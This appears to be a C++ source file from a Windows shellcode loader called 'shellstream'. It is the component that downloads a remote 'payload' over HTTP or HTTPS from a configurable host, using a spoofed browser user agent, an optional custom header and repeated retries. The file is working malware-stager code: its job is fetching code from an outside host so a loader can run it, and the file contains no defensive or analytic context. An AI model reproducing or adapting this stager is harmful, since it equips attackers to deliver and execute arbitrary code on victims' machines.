#include "http.h"

#include <windows.h>
#include <winhttp.h>

#include <string>

#include "util.h"

namespace {

class WinHttpHandle {
 public:
  explicit WinHttpHandle(HINTERNET handle = nullptr) : handle_(handle) {}
  ~WinHttpHandle() {
    if (handle_) {
      WinHttpCloseHandle(handle_);
    }
  }
  WinHttpHandle(const WinHttpHandle&) = delete;
  WinHttpHandle& operator=(const WinHttpHandle&) = delete;

  HINTERNET get() const { return handle_; }
  explicit operator bool() const { return handle_ != nullptr; }

 private:
  HINTERNET handle_ = nullptr;
};

bool get_once(const LoaderConfig& config, std::vector<uint8_t>& output) {
  output.clear();

  const std::wstring agent =
      config.user_agent.empty()
          ? L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
          : config.user_agent;

  WinHttpHandle session(WinHttpOpen(agent.c_str(), WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                    WINHTTP_NO_PROXY_NAME,
                                    WINHTTP_NO_PROXY_BYPASS, 0));
  if (!session) {
    util::debug_log(L"[shellstream] WinHttpOpen failed\n");
    return false;
  }

  WinHttpSetTimeouts(session.get(), 15000, 15000, 30000, 30000);

  WinHttpHandle connection(
      WinHttpConnect(session.get(), config.host.c_str(), config.port, 0));
  if (!connection) {
    util::debug_log(L"[shellstream] WinHttpConnect failed\n");
    return false;
  }

  const DWORD flags = config.https ? WINHTTP_FLAG_SECURE : 0;
  WinHttpHandle request(WinHttpOpenRequest(
      connection.get(), L"GET", config.path.c_str(), nullptr,
      WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags));
  if (!request) {
    util::debug_log(L"[shellstream] WinHttpOpenRequest failed\n");
    return false;
  }

  std::wstring headers;
  if (!config.header_name.empty() && !config.header_value.empty()) {
    headers = config.header_name + L": " + config.header_value + L"\r\n";
  }

  if (!WinHttpSendRequest(
          request.get(),
          headers.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : headers.c_str(),
          headers.empty() ? 0 : static_cast<DWORD>(-1),
          WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
    util::debug_log(L"[shellstream] WinHttpSendRequest failed\n");
    return false;
  }

  if (!WinHttpReceiveResponse(request.get(), nullptr)) {
    util::debug_log(L"[shellstream] WinHttpReceiveResponse failed\n");
    return false;
  }

  DWORD status_code = 0;
  DWORD status_size = sizeof(status_code);
  if (!WinHttpQueryHeaders(
          request.get(),
          WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
          WINHTTP_HEADER_NAME_BY_INDEX, &status_code, &status_size,
          WINHTTP_NO_HEADER_INDEX)) {
    util::debug_log(L"[shellstream] WinHttpQueryHeaders failed\n");
    return false;
  }
  if (status_code != HTTP_STATUS_OK) {
    util::debug_log(L"[shellstream] non-200 response\n");
    return false;
  }

  for (;;) {
    DWORD available = 0;
    if (!WinHttpQueryDataAvailable(request.get(), &available)) {
      output.clear();
      return false;
    }
    if (available == 0) {
      break;
    }
    if (output.size() + available > util::kMaxPayloadBytes) {
      util::debug_log(L"[shellstream] payload exceeds size limit\n");
      output.clear();
      return false;
    }

    const size_t offset = output.size();
    output.resize(offset + available);

    DWORD received = 0;
    if (!WinHttpReadData(request.get(), output.data() + offset, available,
                         &received)) {
      output.clear();
      return false;
    }
    output.resize(offset + received);
    if (received == 0) {
      break;
    }
  }

  if (output.empty()) {
    util::debug_log(L"[shellstream] empty payload response\n");
    return false;
  }
  return true;
}

}  // namespace

namespace http {

bool fetch_payload(const LoaderConfig& config, std::vector<uint8_t>& output) {
  uint32_t attempt = 0;
  for (;;) {
    ++attempt;
    if (get_once(config, output)) {
      return true;
    }

    if (config.max_attempts != 0 && attempt >= config.max_attempts) {
      util::debug_log(L"[shellstream] max download attempts reached\n");
      return false;
    }

    DWORD delay = config.retry_delay_ms;
    if (delay < 100) {
      delay = 100;
    }
    Sleep(delay);
  }
}

}  // namespace http
